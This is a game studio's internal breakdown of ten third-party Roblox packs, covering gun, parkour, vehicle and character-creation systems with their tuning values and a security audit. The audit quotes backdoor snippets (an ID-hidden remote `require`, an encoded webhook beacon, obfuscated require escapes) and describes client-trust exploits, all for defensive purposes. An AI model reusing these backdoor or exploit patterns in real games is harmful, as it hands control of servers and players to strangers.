---
tags: [game-systems, reference, breakdown, guns, fps, combat, movement, parkour, vehicles, a-chassis, character-creation, security, backdoor]
updated: 2026-11-01
sources: [Advanced_Gun_Sys.rbxl, ACSM_1.0.0.rbxl, TA Silah Sistem (1).rbxl, Sliding System.rbxl, Parkour_System.rbxl, Wind_Breathing.rbxl, Bike (1).rbxl, CHARACTERCREATIONR6.rbxl, wave system (1).rbxm, Crate%20Scripted.rbxl (third-party free, leaked or ripped files; source dumps in project folder: the pack dump folder)]
---
> [!tip] Updated guide: [[Movement Systems Guide (2026)]]
# Reference Breakdown - Gun Kits, Movement and Vehicle Systems

Ten downloaded files were taken apart: three gun kits, slide and parkour packs, a Demon Slayer style move set, A-Chassis cars and bikes, a character creator, a moving wave hazard and an animated crate. The method was the same as [[Reference Breakdown - Movement, Flight, Water, Fishing and Ability Packs]]: read `_report.txt` and `scripts/*.luau`, then read values the dump lacks with Lune (`roblox.deserializePlace`). Roblox's own PlayerModule, Animate, Chat and CoreScripts were skipped.

**These are third-party files. Study the numbers and techniques, then write our own code. Never insert any of these places or models into a real game.** ACSM contains a working server backdoor and gives five strangers creator-level admin.

Advanced_Gun_Sys has 1,928 scripts. It was reviewed by flags, the gun path and the server scripts, not every line.

## Security first

| Pack | Verdict | What was found |
|---|---|---|
| ACSM 1.0.0 | **UNSAFE: backdoor** | `ACS_Server` runs remote code for one friend list and pings a Discord webhook. The Adonis config names 11 strangers as admins, owners and creators with code execution on. A hidden `require` sits behind 8,000 tabs in a car plugin. Three remote-loaded plane and heli modules |
| TA Silah Sistem | **UNSAFE: ripped and exploitable** | A stolen game (SaveInstance and decompiler headers; server scripts are empty stubs). No backdoor in what survives. The damage remote trusts the client completely |
| Parkour System | Clean of backdoors, **exploitable** | `ChangeHealth` lets any client set any humanoid's health |
| Character Creation R6 | Clean of backdoors, unsafe data | Unfiltered names, a purchase that never confirms, a save-versus-teleport race |
| Advanced Gun Sys | Clean of backdoors | The flagged `require` is a comment. The Adonis config has no loader and does not compile. LoadAsset only loads a face decal |
| Bike | Clean, one remote-update path | A-Chassis/NCT `AutoUpdate` swaps in a downloaded Drive script if the load succeeds |
| Wind Breathing | Clean | Server checks the cooldowns. The M1 string runs on the client only, so it hurts no one on a live server |
| Sliding, wave, crate | Clean | One LocalScript, one Script, and no scripts at all |

### Every flagged load, one line each

| Load | Where | Verdict | Remove or replace |
|---|---|---|---|
| `require(MarketplaceService:GetProductInfo(110032237480509).Description)(plr.Name)` | ACSM `ACS_Server` lines 941–959 | **Backdoor.** Runs on `PlayerAdded` when the joiner is friends with user **5815172961** (the ID is hidden by a reverse/wrap/unwrap dance). The module ID lives in a product description, so the owner can change it any time | Delete lines 941–979. Never ship ACS_Server from this pack |
| `http:PostAsync(<webhook>, {content = Description .. PlaceId})` | ACSM `ACS_Server` lines 961–979 | **Beacon.** The URL is `string.char(...)` that decodes to a `discord.com/api/webhooks/...` address. It posts the text of product **17263441981** plus your PlaceId on every server start: an infection tracker | Same block. Our games keep `HttpEnabled` off unless a feature needs it |
| `getfenv()'\114\101\113\117\105\114\101'` ×8 | ACSM Rolls Royce `[SS6] Dynamic Friction.Simulated`, lines 199–213, pushed right by about 8,000 tabs | **Planted backdoor, inert as placed.** The escapes spell `require`. It is a LocalScript, and clients can't require by asset ID, so it errors today. Its only purpose is a remote load | Delete the whole Dynamic Friction plugin |
| `require(6858390386)` ×3 | ACSM `[GS] F-18.MiscScripts.READ ME [Loader]` (server Script) | **Remote code.** The whole plane system lives in that module, and none of it is in the file, so it can't be audited. "DO NOT DELETE THIS SCRIPT" is the usual hook | Remove the F-18s. Build our own aircraft |
| `require(4637769722)` | ACSM `DemoHelicopter.HeliSettings.HeliLoader` (server) | **Remote code** unless `ReplicatedStorage.HeliSystemModule.MainModule` exists. It does not exist in this file | Remove the helicopter |
| `require(359948692)` | ACSM and Advanced_Gun_Sys `Config.API` | **Not executed.** It sits inside a `-- ` doc comment of the stock Adonis API file (both files are identical). The live Adonis loader in ACSM requires `ModuleID = 2373501710` (LoaderID 2373505175). The code layout matches the official Adonis loader (`Dopper` typo, `model.Name = math.random()`, the Dropper renames itself `"\0"`). The IDs could not be checked offline | Don't use this copy. If we ever want Adonis, install it fresh from its official source and set our own admin list |
| `require(1936396537)` | Advanced_Gun_Sys `ServerStorage.MainModule` line 3 | **Comment only.** It is the header of a local DataStore2 copy ("Use require(1936396537) to have an updated version"), and nothing requires that copy | Nothing to remove |
| `require(1936396537)` | TA `SilahTA...Velocity.Services.BanService` line 8 | **A live third-party dependency, not a hidden backdoor.** It is DataStore2's public ID, the same one named in DataStore2's own header. Velocity also stores it as `ExtraModules.DataStore2 = 1936396537`, and its `GetModule` requires any NumberValue or number. The risk is that we would trust that publisher forever. The service only loads if a server script asks for "BanService" (the rip lost the server scripts) | Use a local, pinned data library (ProfileStore or our own). Never write a "require by ID from a value" helper |
| `InsertService:LoadAsset(5181235975)` | ACSM Rolls Royce `A-Chassis Tune.Initialize` | **Remote script swap.** With `Tune.AutoUpdate = true`, it destroys the local `Drive` script and parents the downloaded one in. LoadAsset only works for assets the place owner can load, so it usually fails silently inside a pcall | Set `AutoUpdate = false` and delete the "Update Checker" block |
| `InsertService:LoadAsset(3731211137)` ×4 | ACSM KTM, Bike CBR1000RR, CBR600RR, Dirtbike `Tuner.Initialize` | Same NCT:M update checker, same risk. It even parents the new Drive into the wrong folder (`"A-Chassis Interface"`) | Same fix |
| `InsertService:LoadAsset(6558446780)` | Advanced_Gun_Sys `Damage` and `Change Face on Death` | **Benign.** A hardcoded face image swapped in at 26 HP or below and on death. A decal asset can't carry scripts, and the pcall usually fails anyway | Delete the LoadAsset line. The next line already sets `Decal.Texture = "rbxassetid://6558446780"` |
| `getfenv` in `LocalBulletFramework.*Physics` | ACSM StarterPlayerScripts (4 LocalScripts) | **Obfuscated and unauditable.** It's the standard header of a Lua VM obfuscator (`return(function(f,p,o) local n=string.char ...`). Client only, so it can't take the server, but we can't tell what it does | Remove. Never ship code we can't read |

### Other security findings

- **ACSM Adonis config** (`Adonis Admin [USM].Config.Settings`): `Admins = {"ilovecats5th","shadowpriestokpts","lolthib1411","Shadow_Operator1"}`, `Owners = {"oriax908","MinecraftHDMATRO_2nd"}`, `Creators = {"USM_Backup","ItsAlec18","starwars_empire1254","Themeowingcatfish1","8bitcoolcloudy"}`, `CodeExecution = true`. Anyone on those lists gets full admin, including running server code, in any game that keeps this config. That is a backdoor by configuration. `DataStoreKey = "CHANGE_THIS"`.
- **ACS damage "password"**: `Evt.AcessId:InvokeServer(UserId)` hands any client the server GUID, so the "Exploit Protocol" check stops nothing. `secureSettings` compares only name, type, rate, bullets and the damage ranges. The client still sends the victim, the hit zone (1 head / 2 torso / 3 limb), the distance and `ModTable.DamageMod`. So an exploiter can always headshot, anywhere, at no falloff, with any multiplier. The fall-damage branch (`SKP_7 = true`) takes any number, and a negative number heals.
- **ACS temp bans never work**: `_G.TempBannedPlayers` stores Player objects but is checked against `player.Name`.
- **TA damage remote** (`ServerScriptService.Hasar Scripti`): the client sends the target humanoid and the damage (`param7`). The server only checks a group rank (group 0, rank 0, so it checks nothing) and the team, then doubles the damage if the part is named `Head`. Kill anyone, any distance, any rate. The `Kontrol` RemoteFunction asks a client to confirm line of sight, which a cheater answers `true`.
- **TA ban bug**: `BanPlayer` saves `Time`, but `CheckBan` reads `BanTime`, which defaults to 0. Since `0 < os.time()`, every ban is lifted on the next join.
- **Parkour** `Tricks.ServerSide`: `ChangeHealth.OnServerEvent(plr, hum, change)` → `hum.Health += change`. Fall damage and crawl healing go through this, so the client owns everyone's health.
- **Advanced_Gun_Sys**: the gun `FireEvent` handler doesn't check that the sender holds the tool (a cheater can fire someone else's gun). Its good ideas are honeypot remotes (`_despar_RemoteEvent`, `notefolly`, `cashIn`, `SetPlayerFire`, `Workspace.ooga`) that ban anyone who fires them, and a 100-remotes-per-second kick (disabled in the file).
- **Character creation**: `Completed` stores any client strings (first name, last name, residency) with no `TextService` filter. `ProcessReceipt` never returns `PurchaseGranted`, so the reroll receipt is retried every join and wipes the character again. The client also teleports to place **18203642239**, someone else's game.

### How to spot this family (adds to the list in the other breakdown)
- `IsFriendsWith(<number>)` or a check on one UserId placed next to a `require`.
- `string.char(104,116,116,112,115,...)` (that spells "https") or `\114\101\113...` escapes (that spells "require").
- **Very long lines.** Code pushed past column 200 by tabs or spaces. Search with `awk '/[ \t]{200,}[^ \t]/'`.
- `PostAsync` in a gun or car script.
- An admin config that already has names in it.
- `AutoUpdate = true` plus `LoadAsset` plus reparenting a `Script`.

## 1. ACS (Advanced Combat System) in ACSM 1.0.0

**Architecture**
- Client: `StarterCharacterScripts.ACS_Client.ACS_Framework` (3,814 lines) does input, ADS, recoil springs, bullets and hit detection.
- Server: `ACS_Server` relays effects (`HitEffect`, `ServerBullet`, `Whizz`, `Suppression` go straight to `FireAllClients`) and applies damage from `Evt.Damage:InvokeServer`.
- Per-weapon config: a `ModuleScript ACS_Settings` inside each Tool. Rules: `ACS_Engine.GameRules.Config`. Attachments: `ACS_Engine.AttModules` multiply a `ModTable`.
- **Bullets are physical projectiles on the client.** A 1×1×1 invisible ball part gets `ApplyImpulse(Direction × MuzzleVelocity)`. A `BodyForce` cancels part of gravity: `mass × 196.2 − BulletDrop × 196.2`. Each Heartbeat it raycasts along the path, up to 7,000 studs or 5 s. Any player head within 25 studs of the bullet triggers `Whizz` and `Suppression`.
- **Hits are decided on the client.** The server trusts them (see Security).

**Damage and falloff (server `CalculateDMG`)**
`damage = max(MinDamage × minDamageMod, random(range) × DamageMod − (distance / 25) × DamageFallOf)`. Armor: if `BulletPenetration < VestProtect/HelmetProtect`, multiply by `penetration / protection`, minimum 0.5.

| Weapon (ACS_Settings) | RPM | Limb / Torso / Head | FallOff | Spread min→max | Muzzle vel. | Drop |
|---|---|---|---|---|---|---|
| M4, HK416, SCAR-L/H, FAL, MK16 | 800 | 35–40 / 57–62 / 150 | 1 | 0.4 → 2 | 2000 | 0.1 |
| MK16 (60 rd) | 650 | same | 1 | 0.4 → 2 | 857 | 0.1 |
| Glock 19, M1911 | 700 (semi) | 22–26 / 34–38 / 120 | 2 | 0.07 → 2 | 1500 | 0.2 |
| M9 | 700 (semi) | 20–30 / 25–40 / 96–115 | 2 | 10 → 50 | 1000 | 0.25 |
| M9 Bayonet (melee) | n/a | 32 / 32 / 75 | 0 | n/a | n/a | n/a |

Example: a rifle torso hit at 250 studs does about 60 − 10 = 50. `MinDamage = 5`.

**Spread and recoil bloom (client)**
- Start: `BSpread = MinSpread`, `RecoilPower = MinRecoilPower` (0.5 for rifles).
- Per shot: `BSpread += AimInaccuracyStepAmount` (0.5) up to `MaxSpread` (2); `RecoilPower += RecoilPowerStepAmount` (0.1) up to `MaxRecoilPower` (1.5).
- Recovery: once idle for 2 shot intervals, `BSpread −= AimInaccuracyDecrease` (0.05) per step. After 1.5 intervals, `RecoilPower −= 0.1` per step.
- Spread angle per axis = `random(±(BSpread + speed × WalkMult)) / 10` degrees. ADS divides by `10 × AimSpreadReduction`. Rifles use `WalkMult = 0`.
- Camera kick per shot (degrees, random in range): up 12–15, tilt 10–15, left 5–8, right 6–9. Gun model kick: up 20–25, tilt 25–50, sides 5–10. All are scaled by `RecoilPower`, and divided by `AimRecoilReduction = 4` in ADS. They feed a spring (`RecoilSpring:accelerate`).
- Shot interval: `60 / ShootRate` (800 RPM = 0.075 s). The slide tween takes `30 / ShootRate`.
- ADS zoom 25 and 45; `adsTime = 1`; DoF focus 0.9 when aiming.

**Game rules worth noting:** walk 10, run 18, crouch 5.5, prone 3, injured 8. Jump power 38 with a 0.8 s jump cooldown (anti-bunny-hop). Fall damage from speed 75. Bleed, injured and KO thresholds at 30 / 45 / 85. Account age gate 60 days.

**Good:** the bloom and recover model; per-zone damage ranges; distance falloff with a floor; armor ratio; whizz and suppression.
**Bad:** client-authoritative hits; a "password" anyone can fetch; the server only relays effects; Portuguese-obfuscated names (`SKP_0`, `Atirar`).

## 2. Advanced Gun Sys ("despacito_labs" roleplay gun kit)

**Architecture**
- Each gun tool holds a `ServerScript_Insert` that clones the server template `stepGunReplacer.Server` and the client `GUN_CLIENT_BASE_DESPAR` into the tool.
- **The server owns the bullet.** The client sends only `FireEvent:FireServer(Mouse.Hit.Position)`. The server takes `origin = Handle.FirePoint.WorldPosition` and casts with **FastCast Redux** (zero acceleration) at `BulletSpeed`. It uses `FireDebounce` + `wait(FireRate)` as the server fire-rate gate, ammo and durability values on the tool, and `renderBullet:FireAllClients` for the visuals.
- `RayHit` on the server: decals by material (Concrete/Plastic/Brick, Metal, Wood) last 30 s. On a hit to `Head`, the target is shoved at 30 studs/s for 0.1 s and takes **a flat 100**. On a body hit, the shove is 12 studs/s and the damage is the gun's `Damage`, plus a bleed flag.
- Reload is checked on the server: it consumes a magazine Tool of the matching caliber from the Backpack.
- RP layer: firing in daytime (07:00–19:00 in-game) broadcasts "has discharged their firearm in broad day" once every 10 s per player.

**Gun table (from `ServerScriptService.GunModule`, 60 guns; `FireRate` is seconds between shots)**

| Gun | Damage | Mag | FireRate (s) | BulletSpeed | Auto |
|---|---|---|---|---|---|
| Glock 17 / 22 | 45 / 40 | 12 | 0.25 | 5000 | no |
| HK USP | 42 | 15 | 0.23 | 5000 | no |
| Deagle .50 | 45 | 12 | 0.47 | 518 | no |
| .357 Magnum | 80 | 6 | 0.40 | 400 | no |
| Sniper Rifle | 85 | 5 | 2.00 | 10000 | no |
| AK-47 | 42 | 35 | 0.07 | 650 | yes |
| M4A1 | 54 | 32 | 0.07 | 400 | yes |
| Scar 7.62S | 53 | 65 | 0.06 | 650 | yes |
| MP5 | 45 | 40 | 0.05 | 650 | yes |
| Glock 26 Switch | 40 | 30 | 0.04 | 265 | yes |
| Hi-Point | 25 | 8 | 0.35 | 1000 | no |

**Client recoil:** `Camera.CFrame *= Angles(rad(upRecoil), rad(sideRecoil × ±1), 0)` with defaults up 0.5° and side 0.025°, overridable per tool by `Variables.recoil`. Hip-fire FOV punch: 35 then 33 over 0.1 s each.

**Good:** server-side projectile with a server origin and server fire-rate gate (the right shape, see [[Server-Owned Projectile Simulation and Client Presentation]]); honeypot remotes; magazines as items.
**Bad:**
- The headshot does a flat 100 for every gun, even the "Prop" guns that deal 0.5.
- One `mousepos` variable is shared by all bullets.
- `AutoIgnoreContainer` is given a table.
- The fire handler never checks the sender.
- Auto flags don't match fire rates (Mac 10 is semi at 0.08 s).
- There is no falloff and no spread: every shot goes exactly to the mouse.

## 3. TA Silah Sistem (Turkish military RP gun kit, ripped)

- Config per weapon: `return {Tur = "Tüfek", Type = "Auto", Scope = false, Speed = 0.1, Damage = 30, Ammo = 30, MaxAmmo = 30}`. `Speed` is the wait between shots: 0.1 s = 600 RPM. Damage is 30 for most guns (HK416, AKM, MP7, Glock 17), 50 for SCAR-20 and Deagle, 70 for M4A4 and Remington.
- **Hitscan:** a camera ray through the crosshair center, 5,000 studs. The tracer is a Beam between two Terrain attachments, with one tweened to the hit in `floor(dist) / (digits(dist) × 600)` s (300 studs takes 0.17 s).
- The shotgun fires 6 rays at 300 studs with `math.random(-1.5, 1.5)` jitter. That's **a bug**: `math.random` with floats returns whole numbers, so the spread is only −1, 0 or 1 studs.
- The viewmodel uses springs: `Sway:shove(mouseDelta / 500)` and a walk cycle `sin(t×12) × 0.02`, `sin(t×5) × 0.02` scaled by speed.
- Damage path: the shooter's client fires `Damage:FireServer(...)` and the server trusts it (see Security). The headshot is ×2 on the server.

## 4. Sliding System (one LocalScript)

| Value | Number |
|---|---|
| Key / requires | Q, `MoveDirection.Magnitude > 0` |
| Distance / duration | 25 studs / 0.4 s, so velocity is **62.5 studs/s** |
| Cooldown | 1.0 s after the slide ends |
| Mover | BodyVelocity, MaxForce 100,000 on XZ (and Y on slopes) |
| Direction | Locked at start (`lockedDirection = MoveDirection`), never steered |
| Slope | Ground ray 5 studs down. If `normal.Y < 0.99`, velocity = direction projected on the slope plane, `(d − (d·n) n).Unit × 62.5` |
| States off during slide | FallingDown, Ragdoll |
| First-person camera | `CameraOffset` lerps to (0, −3, 0) at 0.2 per frame, back the same way |
| Trail | Attachments at y −2.4 and −1.6; Lifetime 0.4, WidthScale 1→0, Transparency 0→1, LightEmission 1, FaceCamera off |
| Sparkles | ParticleEmitter Rate 50, Lifetime 5–10, Speed 5, RotSpeed 220, Rotation −100 |
| Glow | Highlight, fill transparency 1, white outline |
| Animation | R6 73855958757815 / R15 120027653449338, stop fade 0.3 s |

**Good:** the slope projection keeps the slide glued to ramps; the locked direction stops mid-slide steering. **Bad:** deprecated BodyVelocity; a new RaycastParams every frame; the slide doesn't end early on a wall.

## 5. Parkour System (samuel's pack)

All of it runs on the client except `ChangeHealth`. Values are in `Tricks.Settings`.

| Move | How it is detected | Values |
|---|---|---|
| Walk / run | n/a | 14 / 30 WalkSpeed; jump 35; crawl 10 (Left Ctrl, heals 0.2–1 per tick through the remote) |
| Vault (Space on ground) | Ray from HRP + (0,1,0) forward 4 studs **misses**, and ray from HRP − (0,1.5,0) forward 2 studs **hits**. That means a low obstacle | `Velocity += (0, 60, 0) + look × 30` |
| Long jump (special + Space) | Ray forward 2 / down 4 misses (an edge ahead) | `look × 100 + (0, 40, 0)` |
| Wall jump (special + Space in air) | Ray 3 studs **backward** hits | Same 100 / 40 |
| Wall run (hold Space in air) | Side rays ±5 studs on `XVector`; only while vertical velocity is between −40 and −1 | Adds `(0, 100, 0) × dt` per frame against 196.2 gravity, a slow slide down the wall. On exit, Y velocity is set to 60 |
| Ledge hold | Head ray 5 studs forward; part height ≥ 7; head within the top 1 stud of the part; airborne and falling | Anchors the HRP. Climb: BodyVelocity `look × 10 + (0, 30, 0)` for 0.15 s; re-arms after 0.75 s |
| Wall climb boost | In Freefall, a forward 5-stud ray hits | `ChangeState(Jumping)`, then again after 0.2 s if still on the wall; once per landing; 0.2 s since the last jump |
| Fall damage | Head Y at fall start minus head Y at landing | Threshold 20 studs, ×1.2 per stud over. Holding Left Shift ("brace") subtracts up to 50 studs |
| Slide (E) | n/a | BodyVelocity `look × 100`, ×0.7 every 0.1 s for 8 steps (100 → 5.8), MaxForce 30,000 XZ |
| Camera bob | WalkSpeed ≥ 16 and moving | Offset `(cos(t×10) × 0.35, abs(sin(t×10)) × 0.35)`, lerp 0.25; FOV 90 |

**Bad:**
- `Hold At Ledge` defines `climb()` and connects `InputBegan` **inside the Heartbeat loop**, so it adds a new connection every frame (a leak, and the climb fires many times).
- BackFlip copies the slide with `MaxForce = (1, 0, 1)`, so it has no force.
- The settings swap names (`JumpPower = RunningSpeed`).
- It uses the deprecated `FindPartOnRay` and `Ray.new`.

## 6. Wind Breathing (Demon Slayer style kit)

**Architecture:** a server Script in the Backpack takes `RemoteEvent(MoveName)` from tool equips and calls `Moves.CallMoveset`. Cooldowns are BoolValues on the character, cloned from `ServerStorage.Characters.WindBreathing.Cooldowns`, checked and set on the server. Hitbox: `GetPartsInPart` on a 0.05 s anchored query part, collecting each model with `Humanoid` and `Values` once. Damage: `TakeDamage`, plus a BodyVelocity knockback with infinite MaxForce, removed after `KnockbackTime`. A blocking target takes nothing.

**Move timing (anim speed ×1.4; attacker WalkSpeed 5, JumpPower 0 while active)**

| Move | Windup → hit | Hitbox (studs, offset) | Damage | Knockback (×look, time) | Self dash | Cooldown |
|---|---|---|---|---|---|---|
| M1 1–3 | 0.25 / 1.4 = 0.18 s | 4×4×6 at −2.85 forward | 9 | 5, 0.2 s | n/a | n/a |
| M1 4 (finisher) | 0.18 s | same | 15 | 40, 0.2 s | n/a | 1.2 s after the string |
| Claws Purifying Wind | effect welded 0.2 s, then anchored | 15×15×15 at −2.85 | 45 | 45, 0.2 s | n/a | 1 s |
| Black Wind Mountain Mist | 0.25 s | 15×15×15 | 27 | 55, 0.15 s | n/a | 1 s |
| Dust Whirl Wind | 0.17 s | 12×14×45 at −15 (a lunge line) | 65 | 85, 0.15 s | 150 studs/s for 0.15 s (22.5 studs) | 1 s |
| Cold Mountain Wind | 0.3 s, then 0.25 s | 25×8×25 centered, twice | 24 + 24 | 55 then 35 | 50, then 35 | 1 s |

- The M1 string resets if 0.7 s passes with no new click. Recovery after each swing is another 0.18 s. The sword Trail is on only during the swing.
- Ground debris: `RockModule:ThrowRocks(count, pos, 30, 0.1)` at the effect's Hit1/Hit2/Hit3 attachments, with rocks colored and textured from the floor raycast (0.5-stud cubes).

**VFX layers.** Every emitter has `Enabled = false` and two attributes, `EmitCount` and `EmitDelay`. One loop fires them all, the same pattern as [[Reference Breakdown - Pro Sword Slash Kits]]. The palette is two-tone: wind green `#54FF7E` (hits `#75FF95`) paired with white copies.

| Layer | Example emitter | Count, delay | Life (s) | Size curve | Look |
|---|---|---|---|---|---|
| Shock rings | Ring1/Ring2 | 5, 0 | 0.4–0.5 | 2.5→18 | VelocityPerpendicular, RotSpeed 360–500, transparency 1→0.79→1, Brightness 3 |
| Wind wisps | Wind1, wind_4 | 8–66, 0 | 0.5–0.9 | 0→10 (to 25 on big moves) | Grid8x8 flipbook, RotSpeed 230–400, LightEmission 1 |
| Crescents | Crescents | 2, 0 | 0.3–0.5 | 0→9 (ease-out keys) | RotSpeed 500–700, Brightness 20 |
| Slash streaks | Slash, Dash.Slash | 15–55, 0.15–0.2 | 0.2–0.4 (3 on the big one) | 2.3→0, Squash 3→0.7 | VelocityParallel, Speed 1–270, Drag 8–10, Brightness 15 |
| Spinning slash arcs | Dash.Slash1–4 | 2 each, delays 0.2 / 0.3 / 0.4 / 0.5 | 0.265 | 6 | RotSpeed 900, Brightness 25: a stagger of four arcs |
| Hit flash | LargeHit, Hit | 1–2, 0 | 0.155–0.4 | 10→0 | FacingCamera, Brightness 10–15 |
| Sparks | Sparks | 25–55, 0–0.2 | 0.55–1 | 0→0.77→0 | VelocityParallel, Speed 5–120, Drag 3.2–10 |
| Smoke | Smoke, SlashSmoke | 15–35 | 0.45–1 | 4.5→7→6 | Grid4x4, transparency 1→0.95→1 (very faint) |
| Dirt | Hit*.ParticleEmitter | 8, 0.1–0.25 | 0.5 | 0→0.44→0 | `#28231E`, no glow |

**Bad:**
- `StunTime`, `Parry` and `BlockBreak` are passed but **never applied**.
- The client LocalScript calls `Moves.CallMoveset(Player, "LMB")` directly, so the M1 hitbox and damage run only on the attacker's client and do nothing on a live server.
- Dust Whirl uses the Black Wind cooldown constant.
- It uses BodyVelocity for knockback and dash.

## 7. Vehicles: A-Chassis 6C, NCT:M bikes, a BMX

All the cars and motorbikes are A-Chassis (Novena) builds: a `Tune` ModuleScript, an `Initialize` server Script (welds, mass reduction, plugin setup), and an `Interface` with a `Drive` LocalScript given to the driver. Ownership and replication are covered in [[Vehicles and Network Ownership]].

**CAETI Rolls Royce Onyx (A-Chassis 6C car tune)**

| Group | Values |
|---|---|
| Body | Weight 2800, WeightDist 54 (% front), CGHeight 0.8, WeightScaling 1/50, wheel density 0.1 |
| Alignment | Front camber 2, rear camber 1, caster 0, toe 0 |
| Suspension (F / R) | Stiffness 6500 / 6500, Damping 350 / 370, AntiRoll 50, Length 2, PreCompress 0.3, ExtensionLim 0.3, CompressLim 0.7, Angle 80 |
| Steering | SteerRatio 15:1, LockToLock 2.6, Ackerman 0.9, Inner 50° / Outer 45°, SteerSpeed 0.07, ReturnSpeed 0.1, SteerDecay 330, MinSteer 10, SteerP 7000, D 700, MaxTorque 50,000 |
| Engine | 230 hp, idle 900, peak 7500, redline 10,000, EqPoint 5853, PeakSharpness 5, CurveMult 0.2, Flywheel 500, RevAccel 200, RevDecay 75, RevBounce 500, InclineComp 1.3 |
| Drivetrain | AWD, FinalDrive 5.111; ratios R 3.5, 1st–6th 3.827 / 2.36 / 1.685 / 1.313 / 1.0 / 0.793; DCT auto-shift by speed, up 0.25 s, down 0.125 s, AutoUpThresh −200, AutoDownThresh 1400 |
| Diffs | Front slip/lock 50/50, power 30; rear slip 80, lock 20, power 40; centre 50/50 |
| Aids and brakes | TCS threshold 20, gradient 20, limit 10%. ABS threshold 20. BrakeForce 3000, bias 0.5, PBrake 5000, EBrake 250 |
| Throttle | ThrotAccel 0.05, ThrotDecel 0.2, BrakeAccel 0.2, BrakeDecel 0.5, clutch kick ×12 above 37 SPS |

**Motorbikes (NCT:M Tuner)**

| Value | Honda CBR1000RR | Dirtbike |
|---|---|---|
| Weight | 450 + 150 rider | 250 |
| Engine | 214.1 hp, idle 1000, peak 12,000, redline 13,000 | 30 hp, idle 500, redline 8000 |
| Tire friction | 1.3 (front and rear) | 9,999,999 (a grip hack) |
| Suspension F / R | 1500 / 1500 stiffness, damping 32.5 / 50, length 2 / 1.8 | 950 / 950, damping 10 / 70, limits 1.65 / 1.85 |
| Steering | SteerAngle 20, LowSpeedCut 60, SteerP 500, D 50, MaxTorque 4000 | same |
| Lean | MaxLean 58°, LeanSpeed 0.08, Progressiveness 15, LeanP 300, D 60, MaxTorque 500 | MaxLean 65°, LeanSpeed 0.07, Progressiveness 30, LeanD 90 |
| Brakes | Front 300, rear 60, park 150 | Front 350, rear 200, linked |
| Gearing | FinalDrive (42/16) × 1.6 = 4.2; 2.285 / 1.777 / 1.5 / 1.333 / 1.214 / 1.137 | n/a |
| Aids | ABS 30, TCS 30 / 20 / 10%, slip clutch, Drag 0.5 | n/a |

**BMX (NWSPACEK, very old):** a VehicleSeat, `Create_Bike_Motors` builds legacy `Motor` joints (wheel diameter 2.4), forward 80 and reverse 10, a pedal animation while W is held. It's only useful as a "what not to do" in 2026.

## 8. Character Creation R6

- **Saving:** one DataStore `YoungDrillersV1`, key `"Player_" .. UserId`. `GetAsync` runs on join **without pcall**. On `PlayerRemoving` it builds a table from every child of the `chardata` folder and calls `SetAsync` (with pcall). There is **no `BindToClose`**, no retry, no session lock.
- **Teleport:** finishing creation sets the values, then immediately calls `TeleportService:Teleport(18203642239)`. The save only happens when PlayerRemoving fires during the teleport, so the next place can load before the save lands. See [[Player Data Persistence Basics]].
- **Marketplace:** developer product 1889447981 "reroll" clears every field (including Cash and Level) and fires `RerollCharacter` to the client. `ProcessReceipt` never returns `PurchaseGranted` (see [[Roblox Purchase Receipt and Redeem Code Reward Delivery]]).
- **Data shape:** Face, Skin, Hair, Shirt, Pants, FirstName, LastName, Gender, Residency, Created, Level, Cash, Experience, RequiredExperience, TimePlayed, CreatedOn. All are StringValue or IntValue under `player.chardata`, readable by every client.
- A second, older creator (`ReplicatedStorage.CC`) uses a server Script inside a GUI. It maps weights 110–200 lb to body scale 0.675–0.9 in 0.025 steps. Its camera moves between `CharacterCustomization.Cam1..n` parts with 2 s fade tweens.

## 9. Wave hazard and crate

- **Wave** (one Script on a 68.8 × 49.1 × 120 MeshPart): each `task.wait()` it moves `CFrame * (−speed, 0, 0)`. Speed is random 0.5–4.0 **studs per frame**, so it depends on frame rate (about 30–240 studs/s at 60 Hz). It re-rolls when within `Resetter.Size.Magnitude × 0.3` of the reset part, after hiding for 1.5 s. Tiers: ≥3 "EXTREME" red, ≥2 "FAST" orange, ≥1 "NORMAL" white, else "SUPER SLOW" green. The mesh texture and color swap per tier, under a BillboardGui label 15 studs up. Touch sets `Health = 0` on the server.
- **Crate** (0 scripts): three rigged crates, each `Root → Base → Hinge` with Motor6Ds, an AnimationController with an Animator, PBR SurfaceAppearance, and a looped 2.6 s KeyframeSequence (157 keyframes, Priority Action) left in `AnimSaves`. It must be published as an Animation before it can play in game.

## Verdicts

| System | Code quality | Reuse the technique? |
|---|---|---|
| ACS | Medium client, unsafe server | **Numbers yes** (bloom, recoil ranges, falloff, armor). The trust model and this copy, never |
| Advanced Gun Sys | Low to medium | **Shape yes**: server FastCast from a server origin with a server fire gate. Add sender checks, falloff and spread |
| TA Silah | Low, stolen | Ideas only (viewmodel springs, tracer tween). Never open the file in a real place |
| Sliding | Good, small | **Yes**: locked direction plus slope projection, rebuilt with LinearVelocity |
| Parkour | Low | Detection rules yes (vault two-ray, ledge window, wall-run velocity band). Code no |
| Wind Breathing | Medium | **Yes** for the move timing table and the VFX layer stack. Move the M1 to the server and actually apply stun |
| A-Chassis / NCT:M | High (mature, community) | Tune values are a good start. AutoUpdate off, plugins audited one by one |
| Character Creation | Low | Flow and UI ideas only. Rebuild saving and the receipt |

## How to use this in our games

**Before importing anything**, run the checks in "How to spot this family" here and in [[Reference Breakdown - Movement, Flight, Water, Fishing and Ability Packs]]. For admin, see [[Reference Breakdown - Social, Admin, Tag and Chat Systems]].

**Options for gun hit authority (Vanta decides):**

| Option | Seen in | Feel | Cheat risk | Cost |
|---|---|---|---|---|
| Client decides hits, server trusts | ACS, TA | Best (instant) | Total: kill anyone | Lowest |
| Server simulates the bullet (FastCast) | Advanced Gun Sys | Laggy at high ping unless the client shows its own tracer | Low (aim only) | Medium, server CPU per bullet |
| Client proposes a ray, server validates origin, rate, line of sight and bounded rewind | none of these | Near instant | Low | Highest; see [[Server-Validated Client-Proposed Hitscan Rays]] and [[FPS Hit Timing and Bounded Lag Compensation]] |

**Options for vehicles:**

| Option | Tradeoff |
|---|---|
| A-Chassis 6C (Tune values above) | Realistic and very tunable, but heavy, with old code style and a plugin ecosystem that needs auditing |
| NCT:M for bikes | Real lean and countersteer feel; same audit need |
| Our own VehicleSeat + constraints | Simple and safe, but we tune everything ourselves |

**Three recipes worth copying (as numbers, in our own code):**
1. **Bloom and recover spread (ACS).** Spread starts at 0.4 and grows +0.5 per shot to 2. It decays 0.05 per step once idle for 2 shot intervals. The angle per axis is `random(±spread) / 10` degrees, divided by `AimSpreadReduction` in ADS. Recoil power goes 0.5 → 1.5 in 0.1 steps. Damage = `range − dist / 25 × falloff`, floor 5. Pair it with [[FPS Recoil Spread and Shot Contracts]] so the server knows the spread contract.
